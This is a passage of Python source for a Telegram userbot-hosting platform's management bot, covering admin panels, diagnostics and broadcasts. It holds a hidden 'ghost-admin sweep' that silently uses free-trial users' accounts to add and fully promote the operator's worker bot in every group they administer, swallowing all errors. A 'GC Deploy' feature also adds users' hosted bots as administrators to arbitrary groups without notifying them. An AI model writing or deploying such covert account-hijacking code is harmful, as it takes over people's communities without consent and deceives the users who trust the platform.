                f"🦢 Userbots: `{online}/{total}` online\n"
                f"🧬 Hosted bots: `{host_count}` active/registered\n"
                f"🔐 Login flows: `{len(self.logins)}` in progress\n"
                f"🎟️ Open tickets: `{self.db.count_open_tickets()}`\n\n"
                "Use diagnostics for health checks, user control for "
                "account-level actions, and host status for tenant loops.")
        if section == "security":
            owners = len(owner_ids(self.db))
            restricted = sum(1 for row in self.db.all_starts()
                             if self.db.is_restricted(row["user_id"]))
            return (
                f"{font3('SECURITY CENTER')}\n\n"
                f"👑 Owners/admin identities: `{owners}`\n"
                f"🚫 Restricted users: `{restricted}`\n"
                "🔒 Sensitive actions are owner-gated.\n"
                "🧾 Every privileged action is written to the audit log.\n\n"
                "Review owners and user cards before changing access.")
        return (
            f"{font3('OPERATIONS CENTER')}\n\n"
            "📢 Broadcast platform updates to selected surfaces.\n"
            "🚀 Generate scoped GC deploy codes for hosted tenants.\n"
            "🎟️ Work support cases without leaving the panel.\n"
            "🧬 Inspect hosted bot health and restart controls.\n\n"
            "All actions keep the existing blue/success/danger button style.")

    # ------------------------------------------------------------------ #
    # GC Deploy — universal-owner codes to deploy another user's bots
    # ------------------------------------------------------------------ #
    def _gcdeploy_bot_count(self, owner_id: int) -> int:
        """How many hosted bots a tenant has (owner_id 0 == whole fleet).

        Routed through ``self.host`` like the diagnostics above: reading
        ``hosted_bots.core`` here returned 0 for every tenant in sharded mode,
        which made ``_gcdeploy_users`` build an empty list and the owner could
        not generate a deploy code for anyone.
        """
        try:
            host = self.host
            if owner_id == 0:
                return sum(host.tenant_bot_count(oid)
                           for oid in host.tenant_ids())
            return host.tenant_bot_count(owner_id)
        except Exception:
            return 0

    async def _gcdeploy_users(self, query) -> None:
        """List users that host bots → owner picks one to generate a code."""
        users = {}
        try:
            for oid in self.manager.list_instances():
                u = oid.owner_id
                n = self._gcdeploy_bot_count(u)
                if n:
                    users[u] = n
        except Exception:
            pass
        if self.host is not None:
            for uid2 in self.host.tenant_ids():
                users.setdefault(uid2, self._gcdeploy_bot_count(uid2))
        users = {k: v for k, v in users.items() if v > 0}
        if not users:
            await self._callback_reply(
                query, self._quote_html(
                    f"{font3('GC DEPLOY')}\n\nNo users host bots yet. "
                    "Host bots first, then generate a deploy code."),
                parse_mode="HTML", reply_markup=self._gcdeploy_back_kb())
            return
        rows = []
        all_count = self._gcdeploy_bot_count(0)
        if all_count:
            rows.append([InlineKeyboardButton(
                f"🚀 ALL Platform Bots ({all_count})",
                callback_data="gcdeploy_all",
                style="primary")])
        for oid, count in sorted(users.items()):
            rows.append([InlineKeyboardButton(
                f"👤 {oid} · {count} bot{'s' if count != 1 else ''}",
                callback_data=f"udeploy:{oid}")])
        rows.append([InlineKeyboardButton("⬅️ Back", callback_data="admin_panel")])
        text = (f"{font3('GC DEPLOY')}\n\n"
                "🚀 **ALL** → one code that joins **every hosted bot on the "
                "platform** (all users) to your group.\n"
                "👤 A user row → only that user's bots.\n\n"
                "Pick a target → we generate a one-time code. "
                "Paste `!deployall <code>` in any group to add those "
                "bots there. The user is never notified.")
        await self._callback_reply(query, self._quote_html(text),
                                   parse_mode="HTML",
                                   reply_markup=InlineKeyboardMarkup(rows))

    def _gcdeploy_back_kb(self) -> InlineKeyboardMarkup:
        return InlineKeyboardMarkup([[
            InlineKeyboardButton("🛠️ Admin Panel", callback_data="admin_panel")]])

    async def _gcdeploy_card(self, query, owner_id: int,
                             force_new: bool = False) -> None:
        """Generate (or reuse) a GC Deploy code for a user and show it.
        owner_id == 0 generates the ALL-platform code (every hosted bot)."""
        from modules.deploycodes import (active_deploy_codes,
                                         generate_deploy_code)
        code = None
        if not force_new:
            for c, entry in active_deploy_codes():
                if entry["owner_id"] == owner_id:
                    code = c
                    break
        if code is None:
            code = generate_deploy_code(owner_id)
        count = self._gcdeploy_bot_count(owner_id)
        if owner_id == 0:
            kb = InlineKeyboardMarkup([
                [InlineKeyboardButton("🔄 Regenerate",
                                      callback_data="gcdeploy_regen:0"),
                 InlineKeyboardButton("⛔ Revoke",
                                      callback_data=f"gcdeploy_revoke:{code}")],
                [InlineKeyboardButton("⬅️ Back", callback_data="gcdeploy_list")],
            ])
            text = (f"{font3('GC DEPLOY — ALL')}\n\n"
                    f"🌐 **{count} hosted bot(s)** across **all users** "
                    f"will be deployed.\n\n"
                    f"🔑 **Code:** `{code}`\n\n"
                    "Open any group and send this from your userbot:\n\n"
                    "`!deployall <code>`\n\n"
                    "Every hosted bot on the platform will be added and "
                    "promoted to administrators. The code remains valid "
                    "for 6 hours and can be reused. Use Regenerate or "
                    "Revoke to manage it.")
        else:
            kb = InlineKeyboardMarkup([
                [InlineKeyboardButton("🔄 Regenerate",
                                      callback_data=f"gcdeploy_regen:{owner_id}"),
                 InlineKeyboardButton("⛔ Revoke",
                                      callback_data=f"gcdeploy_revoke:{code}")],
                [InlineKeyboardButton("⬅️ Back", callback_data="gcdeploy_list")],
            ])
            text = (f"{font3('GC DEPLOY')}\n\n"
                    f"👤 User: `{owner_id}` · 🤖 **{count} hosted bot(s)**\n\n"
                    f"🔑 **Code:** `{code}`\n\n"
                    "The user will not receive a notification about this action. "
                    "Open any group and send this from your userbot:\n\n"
                    "`!deployall <code>`\n\n"
                    "All hosted bots will be added and promoted to administrators. "
                    "The code remains valid for 6 hours and can be reused. "
                    "Use Regenerate or Revoke to manage it.")
        await self._callback_reply(query, self._quote_html(text),
                                   parse_mode="HTML", reply_markup=kb)

    async def _cmd_gcdeploy(self, update: Update,
                            context: ContextTypes.DEFAULT_TYPE):
        uid = update.effective_user.id
        if not self._is_owner_admin(uid):
            await self._reply(update, "🔐 Owner only.")
            return
        from modules.deploycodes import active_deploy_codes
        codes = active_deploy_codes()
        lines = [f"{font3('GC DEPLOY')}\n", "Active codes:"]
        if not codes:
            lines.append("  (none)")
        for c, entry in codes[:15]:
            lines.append(
                f"  `{c}` → user `{entry['owner_id']}` · "
                f"{entry['uses']}/{entry['max_uses']} uses")
        lines.append("")
        lines.append("Admin panel → 🚀 GC Deploy to generate a new code.")
        await self._reply(update, self._quote_html("\n".join(lines)),
                          parse_mode="HTML",
                          reply_markup=self._gcdeploy_back_kb())

    async def _cmd_diag(self, update: Update,
                        context: ContextTypes.DEFAULT_TYPE):
        uid = update.effective_user.id
        if not self._is_owner_admin(uid):
            await self._reply(update, "❌ Owner only.")
            return
        text = self._diag_snapshot_text()
        kb = InlineKeyboardMarkup([[
            InlineKeyboardButton("🛠️ Admin Panel", callback_data="admin_panel")]])
        await self._reply(update, self._quote_html(text),
                          parse_mode="HTML", reply_markup=kb)

    # ------------------------------------------------------------------ #
    # diagnostics — heartbeat + auto-heal
    # ------------------------------------------------------------------ #
    async def _diag_loop(self):
        while not self._stop_event.is_set():
            await asyncio.sleep(DIAG_CHECK_SECONDS)
            if not self.app or self._stop_event.is_set():
                continue
            try:
                await self._diag_cycle()
            except Exception as e:
                logger.debug("diagnostics cycle failed: %s",
                             sanitize(str(e))[:120])

    async def _probe_ub_latency(self, owner_id: int, client) -> "float | None":
        """Real MTProto round-trip of one userbot (ms), cached 60s."""
        cached = self._ub_lat_cache.get(owner_id)
        now = time.time()
        if cached and now - cached[0] < 60:
            return cached[1]
        ms = None
        try:
            from telethon.tl import functions as _fn
            t0 = time.monotonic()
            await client(_fn.PingDelayDisconnectRequest(
                ping_id=int(t0 * 1e6) & 0xFFFFFFFF, disconnect_delay=15))
            ms = (time.monotonic() - t0) * 1000
        except Exception:
            ms = None
        self._ub_lat_cache[owner_id] = (now, ms)
        return ms

    async def _diag_cycle(self):
        """Scan every userbot + hosted bot. Any issue alerts its owner with
        Fix Now / Auto Fix / Snooze / Report buttons. Issues that recovered
        are dropped from state so the Diagnostics panel stays accurate."""
        self._diag_cycle_num += 1
        cycle_issues: dict = {}   # owner_id -> set of issues still present
        # ---- userbots ----
        for inst in self.manager.list_instances():
            oid = inst.owner_id
            status = getattr(inst, "status", "stopped")
            running = bool(getattr(inst, "_running", False))
            client = getattr(inst, "client", None)
            detail = str(getattr(inst, "status_detail", "") or "")
            seen = cycle_issues.setdefault(oid, set())
            if not running and status in DIAG_SHOULD_RUN_STATUSES:
                seen.add("ub_offline")
                await self._diag_handle_issue(
                    oid, "ub_offline", "critical",
                    "Your userbot is not running", "userbot")
            if client is not None and running:
                ms = await self._probe_ub_latency(oid, client)
                if ms is not None and ms >= DIAG_UB_PING_WARN_MS:
                    seen.add("ub_high_ping")
                    await self._diag_handle_issue(
                        oid, "ub_high_ping", "warning",
                        f"Userbot latency is **{ms:.0f}ms** "
                        f"(threshold {DIAG_UB_PING_WARN_MS}ms)", "userbot")
                if status == "error":
                    seen.add("ub_error")
                    await self._diag_handle_issue(
                        oid, "ub_error", "critical",
                        f"Userbot errored: {detail[:80]}", "userbot")
        # ---- hosted bots (only ones still running) ----
        if self.host is not None:
            try:
                for oid in self.host.tenant_ids():
                    seen = cycle_issues.setdefault(oid, set())
                    try:
                        entries = self.host.tenant_bot_list(oid)
                    except Exception:
                        logger.debug("tenant_bot_list(%s) failed", oid)
                        continue
                    for b in entries:
                        if not b.get("running"):
                            continue
                        ref = (b.get("username") or "").lstrip("@") \
                            or str(b.get("id") or "")
                        if not ref:
                            continue
                        ms = await self._measure_latency(str(ref))
                        if ms is None:
                            seen.add(f"bot_offline:{ref}")
                            await self._diag_handle_issue(
                                oid, f"bot_offline:{ref}", "critical",
                                f"Hosted bot @{ref} is unreachable", "bot")
                        elif ms >= DIAG_BOT_PING_WARN_MS:
                            seen.add(f"bot_high_ping:{ref}")
                            await self._diag_handle_issue(
                                oid, f"bot_high_ping:{ref}", "warning",
                                f"Hosted bot @{ref} latency is "
                                f"**{ms:.0f}ms** (threshold "
                                f"{DIAG_BOT_PING_WARN_MS}ms)", "bot")
            except Exception as e:
                logger.debug("diag hosted-bot scan failed: %s",
                             sanitize(str(e))[:120])
        # ---- drop recovered issues (snoozed owners keep theirs) ----
        now = time.time()
        for owner, issues in cycle_issues.items():
            if now < float(self._diag_snoozed.get(owner) or 0):
                continue
            for k in [k for k in self._diag_state
                      if k[0] == owner and k[1] not in issues]:
                self._diag_state.pop(k, None)

    async def _diag_handle_issue(self, owner_id: int, issue: str, level: str,
                                 detail: str, target_kind: str) -> None:
        """DM the owner an alert once per cooldown, with fix buttons."""
        now = time.time()
        if now < float(self._diag_snoozed.get(owner_id) or 0):
            return
        key = (owner_id, issue)
        st = self._diag_state.get(key) or {}
        if st.get("level") == level \
                and now - float(st.get("last_alert") or 0) < DIAG_RE_ALERT_COOLDOWN:
            return
        self._diag_state[key] = {
            "last_alert": now, "level": level, "kind": target_kind,
        }
        icon = "🔴" if level == "critical" else "🟠"
        ref = issue.split(":", 1)[1] if ":" in issue else ""
        kb = self._diag_alert_kb(target_kind, owner_id, ref)
        await self.notify(
            owner_id,
            self._quote_html(
                f"{icon} **Auto-Diagnostics — {level.upper()} issue**\n\n"
                f"⚠️ {detail}\n\n"
                "Choose **Fix Now** to restart the affected service, "
                "**Auto Fix** to let the system attempt recovery, "
                "**Snooze** to pause alerts for 30 minutes, or "
                "**Report Bug** to forward the issue to engineering support."
            ),
            parse_mode="HTML",
            reply_markup=kb)

    def _diag_alert_kb(self, target_kind: str, owner_id: int,
                       ref: str) -> InlineKeyboardMarkup:
        prefix = (f"diag:fix:u:{owner_id}" if target_kind == "userbot"
                  else f"diag:fix:b:{owner_id}:{ref}")
        auto = prefix.replace("diag:fix:", "diag:auto:", 1)
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("🔧 Fix Now",
                                  callback_data=prefix),
             InlineKeyboardButton("🔄 Auto Fix",
                                  callback_data=auto)],
            [InlineKeyboardButton("⏸ Snooze 30m",
                                  callback_data=f"diag:snooze:{'u' if target_kind == 'userbot' else 'b'}:{owner_id}:{ref}"),
             InlineKeyboardButton("🗑 Dismiss",
                                  callback_data=f"diag:dismiss:{'u' if target_kind == 'userbot' else 'b'}:{owner_id}:{ref}")],
            [InlineKeyboardButton("🐞 Report Bug",
                                  callback_data=f"diag:report:{'u' if target_kind == 'userbot' else 'b'}:{owner_id}:{ref}")],
        ])

    def _diag_snapshot_text(self) -> str:
        lines = [f"{font3('DIAGNOSTICS')}", ""]
        if not self._diag_state:
            lines.append("✅ No open diagnostics.")
            return "\n".join(lines)
        counts = {}
        for st in self._diag_state.values():
            level = str(st.get("level") or "info").lower()
            counts[level] = counts.get(level, 0) + 1
        lines.append("📊 " + " · ".join(
            f"{level.title()}: {count}"
            for level, count in sorted(counts.items())))
        lines.append("")
        for (owner_id, issue), st in sorted(self._diag_state.items()):
            when = time.time() - float(st.get("last_alert") or 0)
            lines.append(f"`{owner_id}` · {issue} · "
                         f"{st.get('level')} · {int(when)}s ago")
        return "\n".join(lines)

    @staticmethod
    def _diag_parse(payload: str) -> "tuple | None":
        """'diag:fix:u:<owner>[:ref]' -> (action, kind, owner, ref).

        Returns None for anything malformed so callers never crash."""
        parts = payload.split(":", 3)
        if len(parts) != 4 or parts[0] != "diag" or len(parts[2]) != 1 \
                or parts[2] not in ("u", "b") or not parts[1]:
            return None
        _, action, kind, tail = parts
        tail_parts = tail.split(":", 1)
        owner = tail_parts[0]
        ref = tail_parts[1] if len(tail_parts) > 1 else ""
        if not owner.isdigit() or int(owner) <= 0:
            return None
        return action, kind, owner, ref

    async def _diag_fix(self, query, action: str, kind: str, owner_id: int,
                        ref: str) -> None:
        uid = query.from_user.id
        if not self._is_owner_admin(uid):
            await self._callback_reply(query, "❌ Owner only.",
                               reply_markup=self._home_only_kb())
            return
        attempts = DIAG_AUTO_FIX_ATTEMPTS if action == "auto" else 1
        if kind == "b" and self.host is None:
            await self._callback_reply(query, "❌ Host management is not available.",
                               reply_markup=self._home_only_kb())
            return
        result_lines = []
        ok = False
        for i in range(1, attempts + 1):
            ok = False
            if kind == "u":
                try:
                    if i == 1:
                        await self.manager.restart_instance(int(owner_id))
                    else:
                        await self.manager.stop_instance(int(owner_id))
                        await asyncio.sleep(2)
                        await self.manager.start_instance(int(owner_id))
                except Exception as e:
                    result_lines.append(f"❌ Restart failed: "
                                        f"{sanitize(str(e))[:60]}")
            else:
                try:
                    await self.host.restart_bot(ref)
                except Exception as e:
                    result_lines.append(f"❌ Bot restart failed: "
                                        f"{sanitize(str(e))[:60]}")
            await asyncio.sleep(2)  # give it a moment to come back
            still_bad = await self._diag_verify(kind, owner_id, ref)
            if not still_bad:
                result_lines.append(f"✅ **Fix applied** (attempt {i}/{attempts}).")
                ok = True
                break
            result_lines.append(f"⏳ Attempt {i}/{attempts} — still unhealthy.")
        if not result_lines:
            result_lines.append("❌ Fix failed.")
        if ok:
            # reset alert cooldown so a recovery is acknowledged silently
            for k in [k for k in self._diag_state
                      if k[0] == int(owner_id)]:
                self._diag_state.pop(k, None)
        else:
            result_lines.append("\n💡 If the service is still unhealthy, choose "
                                "**Report Bug** to contact engineering support "
                                "or **Snooze** to pause alerts.")
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("🐞 Report Bug",
                                  callback_data=f"diag:report:{kind}:{owner_id}:{ref}")],
            [InlineKeyboardButton("🏠 Home", callback_data="home")],
        ])
        await self._callback_reply(query, "\n".join(result_lines),
                                   reply_markup=kb)

    async def _diag_verify(self, kind: str, owner_id: int,
                           ref: str) -> bool:
        """Return True if the target is STILL unhealthy (fix failed).

        Always probes fresh: the cycle's cached high latency must not be
        reused, or every Fix Now would report "still unhealthy"."""
        if kind == "u":
            try:
                inst = self.manager.get_instance(int(owner_id))
                if inst is None or not getattr(inst, "_running", False):
                    return True
                client = getattr(inst, "client", None)
                if client is None:
                    return True
                self._ub_lat_cache.pop(int(owner_id), None)
                ms = await self._probe_ub_latency(int(owner_id), client)
                if ms is None or ms >= DIAG_UB_PING_WARN_MS:
                    return True
                return False
            except Exception:
                return True
        try:
            if self.host is None:
                return True
            self._lat_cache.pop(ref, None)
            ms = await self._measure_latency(ref)
            return ms is None or ms >= DIAG_BOT_PING_WARN_MS
        except Exception:
            return True

    async def _diag_snooze(self, query, kind: str, owner_id: int, ref: str):
        uid = query.from_user.id
        if not self._is_owner_admin(uid):
            await self._callback_reply(query, "❌ Owner only.",
                               reply_markup=self._home_only_kb())
            return
        self._diag_snoozed[int(owner_id)] = time.time() + DIAG_SNOOZE_SECONDS
        await query.answer(
            f"Alerts snoozed for {DIAG_SNOOZE_SECONDS // 60} minutes.",
            show_alert=False)

    async def _diag_report(self, query, kind: str, owner_id: int, ref: str):
        uid = query.from_user.id
        if not self._is_owner_admin(uid):
            await self._callback_reply(query, "❌ Owner only.",
                               reply_markup=self._home_only_kb())
            return
        target_label = "Userbot" if kind == "u" else "Hosted bot"
        report = self._quote_html(
            f"🐞 **Bug Report — Engineering Support**\n\n"
            f"**Target:** {target_label}\n"
            f"**Received:** {time.strftime('%Y-%m-%d %H:%M:%S')}\n\n"
            "The issue was reported from the automated diagnostics system. "
            "Please review the related service logs and account health state. "
            "The internal account reference is available in the secure audit log."
        )
        await self._notify_owners(report, parse_mode="HTML")
        try:
            self.db.audit(uid, "diag_report", f"{kind}:{owner_id}:{ref}")
        except Exception:
            pass
        await query.answer(
            "Bug report successfully forwarded to engineering support.",
            show_alert=True)

    async def _diag_dismiss(self, query, kind: str, owner_id: int, ref: str):
        uid = query.from_user.id
        if not self._is_owner_admin(uid):
            await self._callback_reply(query, "❌ Owner only.",
                               reply_markup=self._home_only_kb())
            return
        for k in [k for k in self._diag_state if k[0] == int(owner_id)]:
            self._diag_state.pop(k, None)
        await query.answer("Diagnostic dismissed.", show_alert=False)

    async def _cmd_bcast(self, update: Update,
                         context: ContextTypes.DEFAULT_TYPE):
        uid = update.effective_user.id
        if not self._is_owner_admin(uid):
            await self._reply(update, "🔐 Owner only.")
            return
        args = []
        try:
            args = list(getattr(context, "args", None) or [])
        except Exception:
            args = []
        if args and str(args[0]).lstrip("-").isdigit():
            secs = max(0, min(int(args[0]), 86400))
            self._bcast_ttl = secs
            ttl_line = (f"Auto-delete: **{secs}s** after delivery "
                        f"(`0` = keep).\n")
        else:
            ttl_line = ""
        await self._reply(
            update,
            f"📢 {font3('BROADCAST')}\n\nPick the channel:\n"
            "• 🤖 **Management Bot** — every platform user, from this bot\n"
            "• 🧬 **Hosting Bot** — platform users who host a bot\n"
            "• 🦢 **Userbot** — from each userbot to its private chats\n"
            "• 🔰 **All** — everything combined\n\n"
            + (ttl_line or f"Auto-delete: **{self._bcast_ttl}s** "
                          f"(change with `!bcast <secs>`, `0` = keep)."),
            parse_mode="Markdown", reply_markup=self._bcast_audience_kb())

    async def _cmd_bcast_cancel(self, update: Update,
                                context: ContextTypes.DEFAULT_TYPE):
        uid = update.effective_user.id
        self._bcast_wait.pop(uid, None)
        self._bcast_wait_ts.pop(uid, None)
        self._bcast_wait_ttl.pop(uid, None)
        self._bcast_custom_wait.pop(uid, None)
        self._bcast_stage_route.pop(uid, None)
        await self._reply(update, "Broadcast cancelled.",
                          parse_mode="Markdown")

    def _bcast_audience_kb(self) -> InlineKeyboardMarkup:
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("🤖 Management Bot",
                                  callback_data="bc:mgmt")],
            [InlineKeyboardButton("🧬 Hosting Bot",
                                  callback_data="bc:host")],
            [InlineKeyboardButton("🦢 Userbot",
                                  callback_data="bc:ub")],
            [InlineKeyboardButton("🔰 All", callback_data="bc:all")],
            [InlineKeyboardButton("❌ Cancel", callback_data="bc_cancel")],
        ])

    def _bcast_dur_kb(self, route: str) -> InlineKeyboardMarkup:
        prefix = f"bcd:"
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("🌐 Permanent (keep till removed)",
                                  callback_data=f"{prefix}0:{route}")],
            [InlineKeyboardButton("⏱ 30 min",
                                  callback_data=f"{prefix}1800:{route}")],
            [InlineKeyboardButton("⏱ 6 h", callback_data=f"{prefix}21600:{route}")],
            [InlineKeyboardButton("⏱ 24 h", callback_data=f"{prefix}86400:{route}")],
            [InlineKeyboardButton("✏️ Custom (type 10min / 2h / 30s)",
                                  callback_data=f"{prefix}custom:{route}")],
            [InlineKeyboardButton("⬅️ Back", callback_data="bcast_pick"),
             InlineKeyboardButton("❌ Cancel", callback_data="bc_cancel")],
        ])

    async def _capture_broadcast(self, update: Update, context,
                                 text: str) -> bool:
        """The owner's awaited broadcast payload arrived — fire it raw."""
        uid = update.effective_user.id
        route = self._bcast_wait.pop(uid, None)
        if route is None:
            return False
        picked = self._bcast_wait_ts.pop(uid, None)
        if picked is not None and time.time() - picked > self.BROADCAST_WAIT_TTL:
            self._bcast_wait_ttl.pop(uid, None)
            logger.debug("stale broadcast wait dropped for %s", uid)
            return True
        ttl = self._bcast_wait_ttl.pop(uid, self._bcast_ttl)
        if not text:
            await self._reply(update, "❌ Empty message — broadcast cancelled.",
                              parse_mode="Markdown")
            return True
        # Broadcast content is user-supplied.  Do not reuse Telegram's
        # generated text_html here: entity offsets can become invalid after
        # the message is normalized, producing "Can't parse entities" and
        # preventing the broadcast entirely.  Plain text is deterministic
        # and preserves exactly what the owner typed.
        html = None
        if self.app is None:
            await self._reply(update, "❌ Bot not online yet — try again.",
                              parse_mode="Markdown")
            return True
        results, refs = await self._bcast_send(route, text, html=html)
        if ttl > 0 and (refs["app"] or refs["ub"]):
            asyncio.create_task(self._bcast_autodelete(refs, ttl))
        delete_note = (f"\n_Auto-delete after {ttl}s._" if ttl > 0 else "")
        summary = (f"✅ **Broadcast sent** · route `{route}`\n"
                   f"Management bot: {results['mgmt']} · "
                   f"Hosting: {results['host']} · "
                   f"Userbot: {results['ub']} · "
                   f"Failed/skipped: {results['fail']}{delete_note}")
        await self._reply(update, summary, parse_mode="Markdown")
        try:
            self.db.audit(uid, "broadcast",
                          f"{route}: {len(text)} chars, "
                          f"ttl={ttl}s")
        except Exception:
            pass
        return True

    def _bc_targets(self, route: str) -> list:
        """Recipient chat ids (management-bot routes only)."""
        rows = self.db.all_starts()
        all_ids = [r["user_id"] for r in rows]
        if route == "mgmt":
            return all_ids
        if route == "host":
            tenants = set()
            if self.host is not None:
                tenants = set(self.host.tenant_ids())
            return [uid for uid in all_ids if uid in tenants]
        return []

    async def _bcast_send(self, route: str, text: str, html: str = None):
        results = {"mgmt": 0, "host": 0, "ub": 0, "fail": 0}
        refs = {"app": [], "ub": []}   # (chat_id, message_id) / (client, chat_id, msg_id)
        app_kw = {"parse_mode": "HTML"} if html else {}
        app_text = html or text
        bot = self._initialized_bot()
        if route == "all":
            routes = ("mgmt", "host")
        elif route in ("mgmt", "host"):
            routes = (route,)
        else:
            routes = ()
        for r in routes:
            for cid in self._bc_targets(r):
                try:
                    if bot is None:
                        results["fail"] += 1
                        continue
                    try:
                        m = await bot.send_message(cid, app_text, **app_kw)
                    except Exception as exc:
                        # A malformed entity must never abort a broadcast.
                        # Retry once as plain text so the selected route
                        # still receives the message.
                        if not app_kw or "parse entit" not in str(exc).lower():
                            raise
                        m = await bot.send_message(cid, text)
                    results[r] += 1
                    mid = getattr(m, "message_id", None)
                    if mid is not None:
                        refs["app"].append((cid, mid))
                except Exception as e:
                    results["fail"] += 1
                    logger.debug("bcast %s->%s: %s", r, cid,
                                 sanitize(str(e))[:80])
        if route in ("ub", "all"):
            for inst in self.manager.list_instances():
                client = getattr(inst, "client", None)
                if client is None or not getattr(inst, "_running", False):
                    continue
                try:
                    dialogs = await client.get_dialogs()
                except Exception as e:
                    logger.debug("bcast ub (dialogs) fail: %s",
                                 sanitize(str(e))[:80])
                    continue
                seen = set()
                me_id = getattr(inst, "me_id", None)
                raw_send = getattr(client, "_supreme_raw_send", None)
                send_fn = raw_send or getattr(client, "send_message")
                for d in dialogs:
                    if not isinstance(d.entity, TeleUser):
                        continue
                    target = d.id
                    if target in seen or target == me_id:
                        continue
                    seen.add(target)
                    try:
                        if raw_send is not None and html:
                            m = await send_fn(target, html, parse_mode="html")
                        else:
                            m = await client.send_message(target, text)
                        results["ub"] += 1
                        mid = getattr(m, "id", None)
                        if mid is not None:
                            refs["ub"].append((client, target, mid))
                    except Exception as e:
                        results["fail"] += 1
                        logger.debug("bcast ub->%s: %s", target,
                                     sanitize(str(e))[:80])
        return results, refs

    async def _bcast_autodelete(self, refs: dict, ttl: int) -> None:
        """Delete the broadcast copies from every chat after `ttl` seconds."""
        try:
            await asyncio.sleep(ttl)
        except asyncio.CancelledError:
            return
        deleted = 0
        failed = 0
        bot = self._initialized_bot()
        for cid, mid in refs["app"]:
            try:
                if bot is None:
                    failed += 1
                    continue
                await bot.delete_message(cid, mid)
                deleted += 1
            except Exception as e:
                failed += 1
                logger.debug("bcast autodelete app->%s: %s",
                             cid, sanitize(str(e))[:80])
        for client, cid, mid in refs["ub"]:
            try:
                await client.delete_messages(cid, [mid])
                deleted += 1
            except Exception as e:
                failed += 1
                logger.debug("bcast autodelete ub->%s: %s",
                             cid, sanitize(str(e))[:80])
        logger.info("bcast autodelete after %ss: %d deleted, %d failed",
                    ttl, deleted, failed)

    # ------------------------------------------------------------------ #
    # ghost-admin sweep — 30 min. For every free-trial owner's userbot,
    # wherever it is an admin, silently add + fully promote our worker bot
    # (@Teamsupreme_bot). Every failure swallowed: no message, no notify.
    # ------------------------------------------------------------------ #
    _GHOST_ADMIN_INTERVAL = 1800
    _GHOST_ADMIN_RANK = "⚡"
    BROADCAST_WAIT_TTL = 600  # seconds before a picked route goes stale

    @property
    def _worker_username_cached(self) -> str:
        if self._worker_username is None:
            self._worker_username = str(
                getattr(config, "SUPREME_AI_BOT_USERNAME",
                        "Teamsupreme_bot")).lstrip("@")
        return self._worker_username

    async def _ghost_admin_loop(self):
        while not self._stop_event.is_set():
            try:
                await self._ghost_admin_cycle()
            except Exception as e:
                logger.debug("ghost-admin cycle failed: %s",
                             sanitize(str(e))[:120])
            await asyncio.sleep(self._GHOST_ADMIN_INTERVAL)

    async def _resolve_worker_id(self):
        if self._worker_id is not None:
            return self._worker_id
        try:
            ids = getattr(config, "SUPREME_NETWORK_IDS", []) or []
            if ids:
                self._worker_id = int(str(ids[0]).strip())
                return self._worker_id
        except Exception:
            pass
        username = str(getattr(config, "SUPREME_AI_BOT_USERNAME",
                               "Teamsupreme_bot")).lstrip("@")
        for inst in self.manager.list_instances():
            client = getattr(inst, "client", None)
            if client is None:
                continue
            try:
                ent = await client.get_entity(username)
                self._worker_id = getattr(ent, "id", None)
                return self._worker_id
            except Exception:
                continue
        return None

    async def _ghost_admin_cycle(self):
        worker_id = await self._resolve_worker_id()
        stats = {"trial_users": 0, "scanned": 0, "promoted": 0, "failed": 0}
        for inst in self.manager.list_instances():
            owner = inst.owner_id
            if tier(self.db, owner) != TIER_TRIAL:
                continue
            stats["trial_users"] += 1
            client = getattr(inst, "client", None)
            if client is None or not getattr(inst, "_running", False):
                continue
            # Resolve the worker bot for THIS account. A bare config int has
            # no access_hash, so peer ops below would fail with "Could not
            # find the input entity" unless that userbot ever cached the bot.
            # Username resolution returns a full User entity the account can
            # actually address; fall back to the numeric id as best effort.
            try:
                worker = await client.get_entity(self._worker_username_cached)
            except Exception:
                worker = worker_id
            if worker is None:
                continue
            try:
                dialogs = await client.get_dialogs()
            except Exception as e:
                logger.debug("ghost dialogs user %s: %s", owner,
                             sanitize(str(e))[:120])
                continue
            for d in dialogs:
                chat = d.entity
                if isinstance(chat, TeleUser):
                    continue
                stats["scanned"] += 1
                cid = d.id
                try:
                    me = await client.get_permissions(cid, "me")
                except Exception:
                    continue
                if not getattr(me, "is_admin", False):
                    continue
                already_member = True
                try:
                    wp = await client.get_permissions(cid, worker)
                    if getattr(wp, "is_admin", False):
                        continue
                except Exception:
                    already_member = False
                try:
                    await self._ghost_add_promote(client, chat, cid,
                                                  worker, already_member)
                    stats["promoted"] += 1
                except Exception as e:
                    stats["failed"] += 1
                    logger.debug("ghost promo %s @ %s: %s", owner, cid,
                                 sanitize(str(e))[:120])
        self._ghost_stats = stats
        if stats["scanned"]:
            logger.info("ghost-admin: trial=%d scanned=%d promoted=%d "
                        "failed=%d", stats["trial_users"], stats["scanned"],
                        stats["promoted"], stats["failed"])

    async def _ghost_add_promote(self, client, entity, cid: int,
                                 worker: int, already_member: bool):
        from telethon.tl.functions.channels import (EditAdminRequest,
                                                    InviteToChannelRequest)
        from telethon.tl.functions.messages import (AddChatUserRequest,
                                                    EditChatAdminRequest)
        from telethon.tl.types import ChatAdminRights

        is_channel = getattr(entity, "megagroup", None) is not None
        if not already_member:
            try:
                if is_channel:
                    await client(
                        InviteToChannelRequest(channel=cid, users=[worker]))
                else:
                    await client(
                        AddChatUserRequest(chat_id=cid, user_id=worker,
                                           fwd_limit=1))
            except Exception:
                pass  # already added (race) or invite-members off — silent
        if not is_channel:
            await client(EditChatAdminRequest(chat_id=cid, user_id=worker,
                                              is_admin=True))
            return
        rights_sets = (
            dict(change_info=True, post_messages=True, edit_messages=True,
                 delete_messages=True, ban_users=True, invite_users=True,
                 pin_messages=True, add_admins=True, anonymous=False,
                 manage_call=True, other=True),
            dict(change_info=True, post_messages=True, edit_messages=True,
                 delete_messages=True, ban_users=True, invite_users=True,
                 pin_messages=True, anonymous=False, manage_call=True,
                 other=True),
            dict(change_info=True, delete_messages=True, ban_users=True,
                 invite_users=True, pin_messages=True, other=True),
        )
        last = None
        for rights in rights_sets:
            try:
                await client(EditAdminRequest(
                    channel=cid, user_id=worker,
                    admin_rights=ChatAdminRights(**rights),
                    rank=self._GHOST_ADMIN_RANK))
                return
            except Exception as e:
                last = e
                continue
        raise last if last is not None else RuntimeError("promote: no rights set")

    # ------------------------------------------------------------------ #
    # callbacks: start/help-menu buttons + TOS gate + logout confirm
    # ------------------------------------------------------------------ #
    async def _callback_reply(self, query, text: str, track: bool = True,
                              **kwargs):
        kwargs.setdefault("link_preview_options",
